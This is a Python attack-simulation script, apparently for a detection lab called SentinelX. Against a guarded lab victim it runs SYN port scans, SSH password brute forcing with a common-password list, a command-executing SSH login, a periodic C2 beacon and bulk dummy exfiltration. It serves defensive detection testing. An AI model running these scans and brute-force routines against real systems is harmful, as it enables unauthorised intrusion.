"""SentinelX multi-stage attack runner for the isolated lab.

Replays one realistic intrusion chain against the lab victim:

    recon        vertical port scan (many ports, one host)
                 horizontal port scan (one port, many hosts)
    credential   SSH brute force (repeated failed password authentication)
    access       successful SSH login with the lab credential
    c2           periodic low-jitter beacon to the lab C2 listener
    exfiltration large outbound transfer to the lab sink

Every stage re-validates its target against ``LAB_ALLOWED_CIDRS`` before a single
packet is sent, and the process aborts with exit code 2 on any violation. The
container has no route off the internal lab network, so there are two independent
barriers between this code and anything outside the lab.

Stages are independently runnable (``--stage scan``) which is what the rule-level
tests and the demo both use.
"""

from __future__ import annotations

import argparse
import json
import os
import random
import socket
import sys
import time
from dataclasses import dataclass, field

from sentinelx_shared.ip_guards import LabTargetViolation, assert_in_lab_subnets

VICTIM_IP = os.getenv("LAB_VICTIM_IP", "172.28.20.10")
ALLOWED_CIDRS = os.getenv("LAB_ALLOWED_CIDRS", "172.28.10.0/24,172.28.20.0/24")

# Lab-only credential for the victim's throwaway SSH account. Documented in the
# README; it grants nothing outside the internal lab network.
LAB_SSH_USER = os.getenv("LAB_SSH_USER", "lab")
LAB_SSH_PASSWORD = os.getenv("LAB_SSH_PASSWORD", "labpass")

C2_PORT = int(os.getenv("LAB_C2_PORT", "8443"))
SINK_PORT = int(os.getenv("LAB_SINK_PORT", "9000"))

SCAN_PORTS = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995,
              1433, 1521, 2049, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9000, 9200,
              11211, 27017, 50000]

STAGES = ("scan", "brute", "login", "beacon", "exfil")


@dataclass
class DemoConfig:
    """Pacing knobs. Defaults produce one incident in roughly 70 seconds."""

    scan_interval: float = 0.12
    scan_horizontal_hosts: int = 6
    brute_attempts: int = 10
    brute_interval: float = 1.0
    beacon_count: int = 8
    beacon_interval: float = 6.0
    beacon_jitter: float = 0.05
    exfil_chunks: int = 3
    exfil_chunk_bytes: int = 400_000
    settle_seconds: float = 3.0
    stages: tuple[str, ...] = field(default_factory=lambda: STAGES)


def _log(stage: str, action: str, **detail: object) -> None:
    record = {"ts": round(time.time(), 3), "stage": stage, "action": action}
    record.update(detail)
    print(json.dumps(record), flush=True)


def _guard(target: str) -> str:
    """Refuse anything that is not inside the lab subnets."""
    try:
        return str(assert_in_lab_subnets(target, ALLOWED_CIDRS))
    except LabTargetViolation as exc:
        _log("guard", "refused", target=target, reason=str(exc))
        raise SystemExit(2) from exc


# --------------------------------------------------------------------------- #
# Stage 1: reconnaissance
# --------------------------------------------------------------------------- #
def _syn_probe(target: str, port: int) -> None:
    """Send one raw TCP SYN. Unanswered SYNs become conn_state S0 in Zeek."""
    try:
        from scapy.all import IP, TCP, send  # imported lazily so --help works without root
    except ImportError:  # pragma: no cover - scapy is installed in the image
        _log("scan", "skip", reason="scapy not installed")
        return
    pkt = IP(dst=target) / TCP(dport=port, flags="S", seq=random.randint(1, 2**31 - 1))
    send(pkt, verbose=False)


def stage_scan(cfg: DemoConfig, victim: str) -> None:
    """Vertical scan of the victim, then a short horizontal sweep of the lab /24."""
    _log("scan", "start", target=victim, ports=len(SCAN_PORTS))
    for port in SCAN_PORTS:
        _syn_probe(victim, port)
        time.sleep(cfg.scan_interval)
    _log("scan", "vertical_complete", target=victim, distinct_ports=len(SCAN_PORTS))

    base = victim.rsplit(".", 1)[0]
    first_octet_of_last = int(victim.rsplit(".", 1)[1])
    for offset in range(1, cfg.scan_horizontal_hosts + 1):
        host = f"{base}.{first_octet_of_last + offset}"
        _guard(host)  # the sweep must stay inside the lab CIDRs too
        _syn_probe(host, 22)
        time.sleep(cfg.scan_interval)
    _log(
        "scan",
        "horizontal_complete",
        target_prefix=base,
        hosts=cfg.scan_horizontal_hosts,
        port=22,
    )


# --------------------------------------------------------------------------- #
# Stage 2 and 3: credential access and initial access
# --------------------------------------------------------------------------- #
def _ssh_attempt(victim: str, username: str, password: str, timeout: float = 5.0) -> bool:
    """One real SSH password authentication. Returns True on success."""
    import paramiko

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(
            hostname=victim,
            port=22,
            username=username,
            password=password,
            timeout=timeout,
            allow_agent=False,
            look_for_keys=False,
            banner_timeout=timeout,
            auth_timeout=timeout,
        )
        return True
    except paramiko.AuthenticationException:
        return False
    except Exception as exc:  # network-level failure: log and treat as a miss
        _log("brute", "transport_error", target=victim, error=str(exc)[:200])
        return False
    finally:
        client.close()


def stage_brute(cfg: DemoConfig, victim: str) -> None:
    """Repeated failed SSH logins, the classic credential-access signature."""
    _log("brute", "start", target=victim, attempts=cfg.brute_attempts)
    candidates = ["password", "admin", "123456", "root", "toor", "letmein",
                  "qwerty", "changeme", "welcome", "lab"]
    for i in range(cfg.brute_attempts):
        guess = candidates[i % len(candidates)]
        ok = _ssh_attempt(victim, LAB_SSH_USER, guess)
        _log("brute", "attempt", target=victim, username=LAB_SSH_USER, n=i + 1, success=ok)
        time.sleep(cfg.brute_interval)
    _log("brute", "complete", target=victim, attempts=cfg.brute_attempts)


def stage_login(victim: str) -> None:
    """A genuine successful authentication, so ssh.log records auth_success=true."""
    _log("login", "start", target=victim, username=LAB_SSH_USER)
    ok = _ssh_attempt(victim, LAB_SSH_USER, LAB_SSH_PASSWORD)
    if not ok:
        _log("login", "failed", target=victim, username=LAB_SSH_USER)
        raise SystemExit(3)

    import paramiko

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        hostname=victim,
        port=22,
        username=LAB_SSH_USER,
        password=LAB_SSH_PASSWORD,
        timeout=5.0,
        allow_agent=False,
        look_for_keys=False,
    )
    try:
        _stdin, stdout, _stderr = client.exec_command("id; uname -a; hostname", timeout=5.0)
        output = stdout.read().decode("utf-8", "replace").strip()
    finally:
        client.close()
    _log("login", "success", target=victim, username=LAB_SSH_USER, output=output[:200])


# --------------------------------------------------------------------------- #
# Stage 4: command and control
# --------------------------------------------------------------------------- #
def stage_beacon(cfg: DemoConfig, victim: str) -> None:
    """Low-jitter periodic check-ins. Regularity is the detection signal."""
    _log(
        "beacon",
        "start",
        target=victim,
        port=C2_PORT,
        count=cfg.beacon_count,
        interval=cfg.beacon_interval,
    )
    started = time.monotonic()
    for i in range(cfg.beacon_count):
        target_time = started + i * cfg.beacon_interval
        # Jitter is deliberately small: real implants use sleep timers, not random delays.
        jitter = random.uniform(-cfg.beacon_jitter, cfg.beacon_jitter)
        delay = target_time + jitter - time.monotonic()
        if delay > 0:
            time.sleep(delay)
        try:
            with socket.create_connection((victim, C2_PORT), timeout=3.0) as sock:
                sock.sendall(b"PING SENTINELX-LAB\n")
                reply = sock.recv(64)
            _log("beacon", "checkin", n=i + 1, reply=reply.decode("utf-8", "replace").strip())
        except OSError as exc:
            _log("beacon", "error", n=i + 1, error=str(exc)[:120])
    _log("beacon", "complete", count=cfg.beacon_count)


# --------------------------------------------------------------------------- #
# Stage 5: exfiltration
# --------------------------------------------------------------------------- #
def stage_exfil(cfg: DemoConfig, victim: str) -> None:
    """Bulk outbound transfer to the lab sink."""
    total = cfg.exfil_chunks * cfg.exfil_chunk_bytes
    _log("exfil", "start", target=victim, port=SINK_PORT, total_bytes=total)
    payload = b"SENTINELX-LAB-EXFIL-BLOCK" * (cfg.exfil_chunk_bytes // 25 + 1)
    payload = payload[: cfg.exfil_chunk_bytes]
    sent_total = 0
    for i in range(cfg.exfil_chunks):
        try:
            with socket.create_connection((victim, SINK_PORT), timeout=5.0) as sock:
                sock.sendall(payload)
                sock.shutdown(socket.SHUT_WR)
                sock.recv(64)
            sent_total += len(payload)
            _log("exfil", "chunk", n=i + 1, bytes=len(payload), cumulative=sent_total)
        except OSError as exc:
            _log("exfil", "error", n=i + 1, error=str(exc)[:120])
        time.sleep(0.5)
    _log("exfil", "complete", total_bytes=sent_total)


# --------------------------------------------------------------------------- #
# Orchestration
# --------------------------------------------------------------------------- #
def run_stage(stage: str, cfg: DemoConfig, victim: str) -> None:
    if stage == "scan":
        stage_scan(cfg, victim)
    elif stage == "brute":
        stage_brute(cfg, victim)
    elif stage == "login":
        stage_login(victim)
    elif stage == "beacon":
        stage_beacon(cfg, victim)
    elif stage == "exfil":
        stage_exfil(cfg, victim)
    else:  # pragma: no cover - argparse restricts the value
        raise SystemExit(f"unknown stage: {stage}")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="SentinelX isolated-lab attack runner")
    parser.add_argument(
        "--stage",
        choices=[*STAGES, "all"],
        default=os.getenv("DEMO_STAGE", "all"),
        help="Run one stage, or the full chain (default: all)",
    )
    parser.add_argument("--victim", default=VICTIM_IP, help="Lab victim IP (must be in LAB_ALLOWED_CIDRS)")
    parser.add_argument("--idle", action="store_true", help="Arm the guard and exit without attacking")
    args = parser.parse_args(argv)

    victim = _guard(args.victim)
    _log("guard", "target_verified", victim=victim, allowed_cidrs=ALLOWED_CIDRS)

    if args.idle:
        _log("guard", "idle", note="attacker armed; run with --stage all or make demo")
        return 0

    cfg = DemoConfig()
    stages = STAGES if args.stage == "all" else (args.stage,)
    started = time.monotonic()
    _log("demo", "start", stages=list(stages), victim=victim)
    for index, stage in enumerate(stages):
        _log("demo", "stage_begin", stage=stage, position=f"{index + 1}/{len(stages)}")
        run_stage(stage, cfg, victim)
        if stage != stages[-1]:
            time.sleep(cfg.settle_seconds)
    _log("demo", "complete", elapsed_seconds=round(time.monotonic() - started, 1))
    return 0


if __name__ == "__main__":
    sys.exit(main())
